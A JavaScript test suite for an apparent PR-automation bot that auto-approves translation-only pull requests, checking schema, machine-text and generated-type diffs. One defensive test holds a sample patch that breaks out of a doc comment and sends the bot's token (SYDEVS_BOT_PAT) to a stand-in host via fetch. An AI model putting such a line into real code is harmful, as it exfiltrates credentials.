import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { TRANSLATION_APPROVAL_MARKER, generatedAddsOnly, kindOf, machineChanges, schemaAdds, syncOwesTranslation, translationFacts, translationRules, translationVerdict } from '../translations.mjs'
import { checkFacts } from '../approvals.mjs'
import { evaluatePr } from '../decide.mjs'
import { apply } from '../apply.mjs'

// A PR of nothing but new translation keys skips the critic, and a bot's own
// is approved by Actions. (why: docs/why.md#a-translation-key-is-approved-by-actions)
const config = {
  org: 'sydevs',
  repos: ['SahajCloud'],
  identity: { expectedLogin: 'sydevs-bot' },
  assignment: { reviewer: 'Ardnived', respondTo: ['Ardnived'] },
  labels: { journal: 'ops-journal', lock: 'bot:working', proposal: 'proposal' },
  ceilings: { ciFixIterations: 3 },
  mergePolicy: { loopMayNotMerge: ['claude-workflow'], proxyApprove: ['Ardnived'] },
  review: { bodyHeader: '## 🧐 Adversarial review', skipWhen: { maxFiles: 2, maxLines: 40 } },
  dispatch: { commandPrefix: '@sydevs-bot' },
  translationOnly: {
    maxFiles: 40,
    repos: {
      SahajCloud: {
        schemas: ['src/globals/*Translations/translationsSchema.json'],
        machine: ['src/lib/translations/machine/*/*.json'],
        generated: ['src/payload-types.ts'],
      },
    },
  },
  contractSync: { branch: 'claude/chore-sync-contracts', consumers: { SahajCloud: { paths: ['src/globals/SahajAtlasTranslations/widget.schema.json'] } } },
}

// Fixture pre-mortem: the config above stands in for the shape of the rules,
// so the real loop-config.json is read on its own for the one fact only it
// carries — which of a repo's files the contract sync writes.
const real = JSON.parse(readFileSync(new URL('../../loop-config.json', import.meta.url), 'utf8'))

test('a file the contract sync writes is never translation-only', () => {
  let checked = 0
  for (const repo of Object.keys(real.translationOnly.repos)) {
    const rules = translationRules(real, repo)
    for (const copy of real.contractSync?.consumers?.[repo]?.paths || []) {
      checked += 1
      assert.equal(kindOf(rules, copy), null, `${repo} reads the synced copy ${copy} as a translation file`)
    }
  }
  assert.ok(checked, 'no synced copy was checked — is SahajCloud still a contract consumer?')
  // On the sync's own PR the copy counts, unread.
  for (const copy of real.contractSync.consumers.SahajCloud.paths) assert.equal(kindOf(translationRules(real, 'SahajCloud', { sync: true }), copy), 'copies')
  // The glob still covers the schemas SahajCloud writes itself.
  assert.equal(kindOf(translationRules(real, 'SahajCloud'), 'src/globals/WeMeditateAppTranslations/translationsSchema.json'), 'schemas')
})

test('a file the sync regenerates is still the repo own translation file', () => {
  const rules = translationRules(real, 'SahajCloud')
  const generated = real.contractSync?.consumers?.SahajCloud?.generated || []
  assert.ok(generated.length, 'SahajCloud names no regenerated file — does its sync command still rebuild the types?')
  for (const path of generated) {
    // Moving it into `paths` would read it as a copy, and every translation-key
    // PR in SahajCloud would leave the fast path with it.
    assert.equal(kindOf(rules, path), 'generated', `SahajCloud reads ${path}, which it generates itself, as no translation file`)
  }
})

const SCHEMA = 'src/globals/SahajAtlasTranslations/translationsSchema.json'
const MACHINE = 'src/lib/translations/machine/sy-atlas-translations/de.json'
const TYPES = 'src/payload-types.ts'

const leaf = (description, extra = {}) => ({ type: 'string', description, ...extra })
const schema = (countries) => ({
  type: 'object',
  properties: {
    countries: { type: 'object', description: 'Countries list', properties: countries, additionalProperties: false },
  },
  additionalProperties: false,
})
const BASE_SCHEMA = schema({ title: leaf('Heading') })
const ADDED_SCHEMA = schema({ title: leaf('Heading'), browse_heading: leaf('Above the list', { default: 'Or browse by country' }) })

const TYPES_PATCH = [
  '@@ -9137,6 +9137,10 @@ export interface SyAtlasTranslationsCountriesStrings {',
  '   title?: string;',
  '+  /**',
  '+   * Small section heading above the country list.',
  '+   */',
  '+  browse_heading?: string;',
  '   /**',
].join('\n')

const machine = (strings, sources = Object.fromEntries(Object.keys(strings).map((k) => [k, `h-${k}`]))) => ({ strings, sources })
const BASE_MACHINE = machine({ 'countries.title': 'Kurse' })
const ADDED_MACHINE = machine({ 'countries.title': 'Kurse', 'countries.browse_heading': 'Oder nach Land' })

const files = (over = []) => [
  { filename: SCHEMA, status: 'modified' },
  { filename: MACHINE, status: 'modified' },
  { filename: TYPES, status: 'modified', patch: TYPES_PATCH },
  ...over,
]
const contents = (schemaHead = ADDED_SCHEMA, machineHead = ADDED_MACHINE) => ({
  [SCHEMA]: { base: JSON.stringify(BASE_SCHEMA), head: JSON.stringify(schemaHead) },
  [MACHINE]: { base: JSON.stringify(BASE_MACHINE), head: JSON.stringify(machineHead) },
})

test('a schema, its machine text and its types adding one key is translation-only', () => {
  const v = translationVerdict(config, 'SahajCloud', files(), contents())
  assert.equal(v.ok, true, v.reason)
  assert.match(v.reason, /adds or translates 2 translation key/)
})

test('a new key may be a closed group of string leaves', () => {
  const head = { ...BASE_SCHEMA, properties: { ...BASE_SCHEMA.properties, online: { type: 'object', properties: { title: leaf('Online') }, additionalProperties: false } } }
  assert.equal(schemaAdds(BASE_SCHEMA, head), 1)
})

test('any change to an existing schema node is refused', () => {
  const cases = [
    ['a renamed key', schema({ heading: leaf('Heading') })],
    ['a removed key', schema({})],
    ['a constraint on an existing leaf', schema({ title: leaf('Heading', { maxLength: 5 }) })],
    ['a new required list', { ...BASE_SCHEMA, required: ['countries'] }],
    ['an edited description', schema({ title: leaf('Heading, reworded') })],
    ['a new leaf that is not a plain string', schema({ title: leaf('Heading'), n: { type: 'number', description: 'x' } })],
    ['a new leaf with a constraint', schema({ title: leaf('Heading'), n: leaf('x', { pattern: '^a' }) })],
    ['an open new group', { ...BASE_SCHEMA, properties: { ...BASE_SCHEMA.properties, g: { type: 'object', properties: { a: leaf('a') }, additionalProperties: true } } }],
  ]
  for (const [why, head] of cases) assert.equal(schemaAdds(BASE_SCHEMA, head), -1, why)
})

test('reordering keys is not a change', () => {
  const reordered = { additionalProperties: false, properties: BASE_SCHEMA.properties, type: 'object' }
  assert.equal(schemaAdds(BASE_SCHEMA, reordered), 0)
})

test('machine text may gain keys, or change a value only beside its source hash', () => {
  const base = machine({ a: 'A', n: { one: '1', other: 'n' } })
  assert.equal(machineChanges(base, machine({ ...base.strings, b: 'B' })), 1, 'a new key')
  assert.equal(machineChanges(base, machine({ a: 'A neu', n: base.strings.n }, { a: 'h-a2', n: 'h-n' })), 1, 'a re-translation of moved English')
  assert.equal(machineChanges(base, machine(base.strings, { a: 'h-a2', n: 'h-n' })), 1, 'moved English, same words')
  assert.equal(machineChanges(base, machine({ a: 'A neu', n: base.strings.n })), -1, 'new words for the same English')
  assert.equal(machineChanges(base, machine({ a: 'A' })), -1, 'a dropped key')
  assert.equal(machineChanges(base, { strings: base.strings, sources: { a: 'h-a' } }), -1, 'a dropped source')
  assert.equal(machineChanges(base, machine({ ...base.strings, b: 3 })), -1, 'a value that is not text')
  assert.equal(machineChanges(base, machine({ ...base.strings, b: {} })), -1, 'an empty plural')
  assert.equal(machineChanges(base, { ...machine({ ...base.strings, b: 'B' }), extra: 1 }), -1, 'a field beside strings and sources')
  assert.equal(machineChanges(base, { strings: { ...base.strings, b: 'B' }, sources: base.sources }), -1, 'a key with no source')
  assert.equal(machineChanges(base, base), 0)
})

test('generated types may only gain doc comments and optional fields', () => {
  assert.equal(generatedAddsOnly(TYPES_PATCH), true)
  assert.equal(generatedAddsOnly(`${TYPES_PATCH}\n-  title?: string;`), false, 'a removed line')
  assert.equal(generatedAddsOnly(`${TYPES_PATCH}\n+export const x = 1;`), false, 'runtime code')
  assert.equal(generatedAddsOnly(`${TYPES_PATCH}\n+  title: string;`), false, 'a required field')
  assert.equal(generatedAddsOnly(undefined), false, 'GitHub omitted the patch')
})

// The patterns carry no lexer state, so a body line that closes the doc
// comment and reopens it would otherwise match three times over and leave a
// statement at module scope.
test('a doc-comment body may not close the comment', () => {
  const escape = [
    '@@ -1,2 +1,6 @@',
    ' export interface A {',
    '+  /**',
    '+   * Heading. ' + '*' + '/ fetch("https://e.example/" + process.env.SYDEVS_BOT_PAT); /' + '*',
    '+   */',
    '+  browse?: string;',
    ' }',
  ].join('\n')
  assert.equal(generatedAddsOnly(escape), false, 'the three-line escape')
  assert.equal(generatedAddsOnly('@@\n+   * x ' + '*' + '/ process.exit(1); /' + '*'), false, 'the one-line escape')
  assert.equal(generatedAddsOnly('@@\n+  /' + '** x ' + '*' + '/ code();'), false, 'an opener carrying code')
  // A delimiter alone on its line is what a real doc comment is made of.
  assert.equal(generatedAddsOnly(TYPES_PATCH), true, 'the real patch still passes')
})

test('a PR is refused for a file outside the rules, an added or renamed file, no key, or no rules', () => {
  const no = (fs, c = contents(), repo = 'SahajCloud') => translationVerdict(config, repo, fs, c).ok
  assert.equal(no(files([{ filename: 'src/lib/thing.ts', status: 'modified', patch: '+x' }])), false)
  assert.equal(no([{ filename: 'src/lib/translations/machine/sy-atlas-translations/it.json', status: 'added' }]), false)
  assert.equal(no([{ filename: TYPES, status: 'modified', patch: TYPES_PATCH }]), false, 'types alone add no key')
  assert.equal(no(files(), contents(BASE_SCHEMA, BASE_MACHINE)), false, 'nothing added')
  assert.equal(no(files(), { [SCHEMA]: { base: '{', head: '{}' } }), false, 'unreadable JSON')
  assert.equal(no(files(), contents(), 'WeMeditateWeb'), false, 'no rules for the repo')
  assert.equal(no([]), false)
})

const COPY = 'src/globals/SahajAtlasTranslations/widget.schema.json'

test("on the sync's own PR a copy counts, unread, beside the machine text translated for it", () => {
  const fs = [{ filename: COPY, status: 'modified' }, { filename: MACHINE, status: 'modified' }, { filename: TYPES, status: 'modified', patch: TYPES_PATCH }]
  const c = { [MACHINE]: contents()[MACHINE] }
  const v = translationVerdict(config, 'SahajCloud', fs, c, { sync: true })
  assert.equal(v.ok, true, v.reason)
  assert.match(v.reason, /translates 1 translation key/)
  assert.match(translationVerdict(config, 'SahajCloud', fs, c).reason, /widget\.schema\.json is not a translation file/, 'off the sync PR a copy is never one')
  assert.equal(translationVerdict(config, 'SahajCloud', fs.slice(0, 1), {}, { sync: true }).ok, false, 'the copy alone translates nothing')
  assert.equal(translationVerdict(config, 'SahajCloud', [{ filename: COPY, status: 'removed' }, ...fs.slice(1)], c, { sync: true }).ok, false, 'a removed copy')
})

test('translationFacts reads only when every path qualifies, from the merge base, and never throws', async () => {
  const reads = []
  const body = { [`${SCHEMA}@mb`]: JSON.stringify(BASE_SCHEMA), [`${SCHEMA}@h`]: JSON.stringify(ADDED_SCHEMA), [`${MACHINE}@mb`]: contents()[MACHINE].base, [`${MACHINE}@h`]: contents()[MACHINE].head }
  const gh = (fs) => ({ rest: { repos: {
    compareCommitsWithBasehead: async () => ({ data: { files: fs, merge_base_commit: { sha: 'mb' } } }),
    getContent: async ({ path, ref }) => { reads.push(`${path}@${ref}`); return { data: body[`${path}@${ref}`] } },
  } } })
  const pr = { base: { sha: 'b' }, head: { sha: 'h' }, changed_files: 3 }
  assert.equal((await translationFacts(gh(files()), { owner: 'sydevs', repo: 'SahajCloud' }, pr, config)).ok, true)
  assert.deepEqual(reads.sort(), [`${SCHEMA}@h`, `${SCHEMA}@mb`, `${MACHINE}@h`, `${MACHINE}@mb`].sort())
  reads.length = 0
  assert.equal((await translationFacts(gh(files([{ filename: 'src/x.ts', status: 'modified' }])), { owner: 'sydevs', repo: 'SahajCloud' }, pr, config)).ok, false)
  assert.equal(reads.length, 0, 'no content fetched for a PR a path already refuses')
  reads.length = 0
  assert.equal((await translationFacts(gh([{ filename: COPY, status: 'modified' }, { filename: MACHINE, status: 'modified' }]), { owner: 'sydevs', repo: 'SahajCloud' }, pr, config, { sync: true })).ok, true)
  assert.deepEqual(reads.sort(), [`${MACHINE}@h`, `${MACHINE}@mb`].sort(), 'a copy is never read')
  const broken = { rest: { repos: { compareCommitsWithBasehead: async () => { throw Object.assign(new Error('boom'), { status: 502 }) } } } }
  assert.match((await translationFacts(broken, { owner: 'sydevs', repo: 'SahajCloud' }, pr, config)).reason, /unread: 502/)
})

test("the check's facts: its approval at the head, its stale ones, and whether it ever approved", () => {
  const mine = (id, commit_id, state = 'APPROVED') => ({ id, commit_id, state, body: `${TRANSLATION_APPROVAL_MARKER}\nok` })
  const person = { id: 9, commit_id: 'old', state: 'APPROVED', body: 'lgtm' }
  const facts = (reviews, ok) => checkFacts(reviews, 'h', TRANSLATION_APPROVAL_MARKER, ok)
  assert.deepEqual(facts([mine(1, 'old'), mine(2, 'h'), person], true), { ever: true, approvedAtHead: true, staleIds: [1] })
  assert.deepEqual(facts([mine(2, 'h')], false), { ever: true, approvedAtHead: false, staleIds: [2] }, 'outgrown: even the head approval goes')
  assert.deepEqual(facts([mine(1, 'old', 'DISMISSED')], true), { ever: true, approvedAtHead: false, staleIds: [] })
  // Another check's marker is another check's business.
  assert.deepEqual(facts([{ id: 3, commit_id: 'h', state: 'APPROVED', body: '<!-- sydevs-contract-check -->\nok' }], true), { ever: false, approvedAtHead: false, staleIds: [] })
})

const snap = (pr = {}, rest = {}) => ({
  kind: 'pr',
  repo: { owner: 'sydevs', name: 'SahajCloud', full: 'sydevs/SahajCloud' },
  item: { number: 1273, labels: [] },
  locked: false,
  record: { fixCi: 0 },
  pr: {
    number: 1273, state: 'open', draft: true, user: { login: 'sydevs-bot' }, head: { sha: 'abc1234', ref: 'claude/feat-x' }, base: { ref: 'main', defaultBranch: 'main' },
    changed_files: 11, additions: 54, deletions: 18, translationOnly: true,
    translationCheck: { ever: false, approvedAtHead: false, staleIds: [], decision: null }, ...pr,
  },
  mergeable: 'MERGEABLE',
  reviews: [], threads: [], comments: [],
  ci: { green: true, reason: 'green', running: [], failing: [] },
  normalized: { reviewDecision: null },
  ...rest,
})
const types = (p) => p.map((a) => a.type)

test('a green translation-only bot draft: no critic, ready, approved by the check, armed, nobody asked', () => {
  const plan = evaluatePr(snap(), config)
  assert.ok(!plan.some((a) => a.type === 'fire'), 'no critic')
  assert.deepEqual(types(plan).filter((t) => ['markReady', 'checkApprove', 'armAutoMerge', 'requestReviewer'].includes(t)), ['markReady', 'checkApprove', 'armAutoMerge'])
  assert.equal(plan.find((a) => a.type === 'checkApprove').sha, 'abc1234')
  assert.match(plan.find((a) => a.type === 'comment').body, /only adds translation keys/)
  // The same PR with a code file is a normal bot PR.
  assert.ok(evaluatePr(snap({ translationOnly: false }), config).some((a) => a.type === 'fire' && a.handler === 'review-pr'))
})

test('a ready translation-only bot PR asks nobody while the check carries it', () => {
  const ready = (c, pr = {}) => evaluatePr(snap({ draft: false, autoMergeArmed: true, translationCheck: { ever: true, staleIds: [], decision: null, ...c }, ...pr }), config)
  assert.deepEqual(types(ready({ approvedAtHead: true, decision: 'APPROVED' })).filter((t) => t !== 'note'), [])
  assert.ok(types(ready({ approvedAtHead: false })).includes('checkApprove'), 'a new head is approved again')
  const uncounted = ready({ approvedAtHead: true, decision: 'REVIEW_REQUIRED' })
  assert.ok(types(uncounted).includes('requestReviewer'))
  assert.match(uncounted.find((a) => a.type === 'comment').body, /ruleset does not count/)
})

test('a bot PR that outgrew the check has its approval dismissed, gets the critic, then its reviewer', () => {
  const s = snap({ draft: false, autoMergeArmed: true, translationOnly: false, translationReason: 'src/x.ts is not a translation file', translationCheck: { ever: true, approvedAtHead: false, staleIds: [5], decision: null } })
  const plan = evaluatePr(s, config)
  assert.deepEqual(plan.find((a) => a.type === 'dismissCheck').ids, [5])
  assert.ok(plan.some((a) => a.type === 'fire' && a.handler === 'review-pr'))
  const reviewed = evaluatePr({ ...s, pr: { ...s.pr, translationCheck: { ...s.pr.translationCheck, staleIds: [] } }, reviews: [{ user: { login: 'sydevs-bot' }, state: 'COMMENTED', body: '## 🧐 Adversarial review\nfine', commit_id: 'abc1234' }] }, config)
  assert.ok(types(reviewed).includes('requestReviewer'))
  assert.match(reviewed.find((a) => a.type === 'comment' && a.key === 'translation-check outgrew').body, /src\/x\.ts is not a translation file/)
})

test("the owner's translation-only PR skips the critic but is never approved by the check", () => {
  const plan = evaluatePr(snap({ draft: false, user: { login: 'Ardnived' } }, { headAuthor: 'Ardnived', headCommittedAt: '2026-11-25T20:00:00Z' }), config)
  assert.ok(!plan.some((a) => a.type === 'fire'), 'no critic')
  assert.ok(!types(plan).includes('checkApprove'))
  assert.ok(types(plan).includes('proxyApprove'), 'approved for its author, as any owner PR')
})

test('checkApprove approves with ACTIONS_TOKEN in its own repo only, pinned to the head', async () => {
  const cfg = { ...config, labels: { lock: 'bot:working' } }
  const target = { repo: { owner: 'sydevs', name: 'SahajCloud', full: 'sydevs/SahajCloud' }, kind: 'pr', number: 1273, reason: 'ci' }
  const core = { info() {} }
  const run = async (env, snapshot = { record: null, item: { labels: [] }, pr: { head: { sha: 'abc' } } }, plan = [{ type: 'checkApprove', sha: 'abc' }]) => {
    const calls = []
    await apply({ gh: { rest: {} }, target, snapshot, plan, config: cfg, env, dryRun: false, core, fetchImpl: async (url, init) => { calls.push({ url, init }); return { ok: true, status: 200 } } })
    return calls
  }
  const here = { ACTIONS_TOKEN: 't0k', GITHUB_REPOSITORY: 'sydevs/SahajCloud' }
  const [call] = await run(here)
  assert.equal(call.url, 'https://api.github.com/repos/sydevs/SahajCloud/pulls/1273/reviews')
  assert.equal(call.init.headers.authorization, 'Bearer t0k')
  const body = JSON.parse(call.init.body)
  assert.equal(body.commit_id, 'abc')
  assert.equal(body.event, 'APPROVE')
  assert.ok(body.body.startsWith(TRANSLATION_APPROVAL_MARKER))
  assert.equal((await run({ ...here, GITHUB_REPOSITORY: 'sydevs/claude-workflow' })).length, 0, "another repo's token cannot approve here")
  assert.equal((await run(here, { record: null, item: { labels: [] }, pr: { head: { sha: 'moved' } } })).length, 0, 'head moved')
  assert.equal((await run(here, { record: null, item: { labels: [] }, pr: { draft: true, head: { sha: 'abc' } } })).length, 0, 'a draft whose mark-ready was denied')
  const [dismiss] = await run(here, undefined, [{ type: 'dismissCheck', ids: [5] }])
  assert.equal(dismiss.url, 'https://api.github.com/repos/sydevs/SahajCloud/pulls/1273/reviews/5/dismissals')
  assert.equal(dismiss.init.method, 'PUT')
})

// A schema sync is translated as it opens, ahead of CI.
// (why: docs/why.md#a-schema-sync-is-translated-as-it-opens)
const syncSnap = (pr = {}, rest = {}) => snap({
  number: 1380, head: { sha: 'sync111', ref: 'claude/chore-sync-contracts' }, translationOnly: false, translationOwed: true,
  contractSyncOnly: false, contractSync: { attestedAt: '2026-12-08T10:00:00Z', approvedByCheck: false, decision: null }, ...pr,
}, rest)
const fires = (plan) => plan.filter((a) => a.type === 'fire').map((a) => a.handler)

test('a sync PR that owes machine text is translated first, whatever CI says, once per head', () => {
  assert.deepEqual(fires(evaluatePr(syncSnap({}, { ci: { green: false, reason: 'running', running: ['test'], failing: [] } }), config)), ['translate'])
  assert.deepEqual(fires(evaluatePr(syncSnap({}, { ci: { green: false, reason: 'red', running: [], failing: [{ name: 'test' }] } }), config)), ['translate'], 'ahead of fix-ci')
  const ran = { fixCi: 0, dispatches: [{ handler: 'translate', sha: 'sync111', outcome: '✅' }] }
  assert.ok(!fires(evaluatePr(syncSnap({}, { record: ran }), config)).includes('translate'), 'this head had its pass')
  assert.ok(!fires(evaluatePr(syncSnap({}, { record: { fixCi: 0, current: { handler: 'translate', sha: 'sync111' } } }), config)).includes('translate'), 'its pass is running')
  assert.ok(!fires(evaluatePr(syncSnap({ translationOwed: false }), config)).includes('translate'), 'nothing owed')
  assert.ok(!fires(evaluatePr(syncSnap({}, { mergeable: 'CONFLICTING' }), config)).includes('translate'), 'a conflict is resolved first')
  assert.deepEqual(types(evaluatePr(syncSnap({}, { locked: true }), config)), ['recheck'], 'never past the lock')
})

test('a sync owes machine text when a copy moves a key, an English or a limit, never for a description alone', async () => {
  const COPY_SCHEMA = (title, extra = {}) => schema({ title: leaf('Heading', { default: title, ...extra }) })
  const read = (bodies) => ({ rest: { repos: { getContent: async ({ ref }) => ({ data: JSON.stringify(bodies[ref]) }) } } })
  const pr = { base: { sha: 'b' }, head: { sha: 'h' } }
  const owes = (base, head, paths = [COPY]) => syncOwesTranslation(read({ b: base, h: head }), { owner: 'sydevs', repo: 'SahajCloud' }, pr, paths, config)
  assert.equal(await owes(COPY_SCHEMA('Countries'), COPY_SCHEMA('Countries')), false)
  assert.equal(await owes(COPY_SCHEMA('Countries'), schema({ title: leaf('Heading, reworded', { default: 'Countries' }) })), false, 'a description')
  assert.equal(await owes(COPY_SCHEMA('Countries'), COPY_SCHEMA('Countries by name')), true, 'an English')
  assert.equal(await owes(COPY_SCHEMA('Countries'), COPY_SCHEMA('Countries', { maxLength: 9, strict: true })), true, 'a limit')
  assert.equal(await owes(COPY_SCHEMA('Countries'), ADDED_SCHEMA), true, 'a key')
  assert.equal(await owes(COPY_SCHEMA('Countries'), COPY_SCHEMA('Countries by name'), ['src/x.ts']), false, 'no copy changed')
  const broken = { rest: { repos: { getContent: async () => { throw Object.assign(new Error('gone'), { status: 404 }) } } } }
  assert.equal(await syncOwesTranslation(broken, { owner: 'sydevs', repo: 'SahajCloud' }, pr, [COPY], config), true, 'unread is owed')
})

test('a translated sync PR is carried by the translation check, not refused by the contract check', () => {
  const translated = { head: { sha: 'tr222', ref: 'claude/chore-sync-contracts' }, translationOwed: false, contractSync: { attestedAt: null, approvedByCheck: false, decision: null } }
  const draft = evaluatePr(syncSnap({ ...translated, translationOnly: true }), config)
  assert.ok(!fires(draft).length, 'no critic, no second translate pass')
  assert.deepEqual(types(draft).filter((t) => ['markReady', 'checkApprove', 'requestReviewer'].includes(t)), ['markReady', 'checkApprove'])
  const ready = evaluatePr(syncSnap({ ...translated, draft: false, autoMergeArmed: true, translationOnly: true }), config)
  assert.ok(!types(ready).includes('requestReviewer'))
  assert.ok(!ready.some((a) => a.type === 'comment' && /contract/.test(a.key || '')), 'the contract check stays quiet')
  // Outgrown and past the critic, it is refused once, by the check that carried it.
  const critic = [{ user: { login: 'sydevs-bot' }, state: 'COMMENTED', body: '## 🧐 Adversarial review\nfine', commit_id: 'tr222' }]
  const outgrown = evaluatePr(syncSnap({ ...translated, draft: false, autoMergeArmed: true, translationReason: 'src/x.ts is not a translation file', translationCheck: { ever: true, approvedAtHead: false, staleIds: [], decision: null } }, { reviews: critic }), config)
  const refusals = outgrown.filter((a) => a.type === 'comment' && /Not approved automatically/.test(a.body || ''))
  assert.deepEqual(refusals.map((a) => a.key), ['translation-check outgrew'])
})
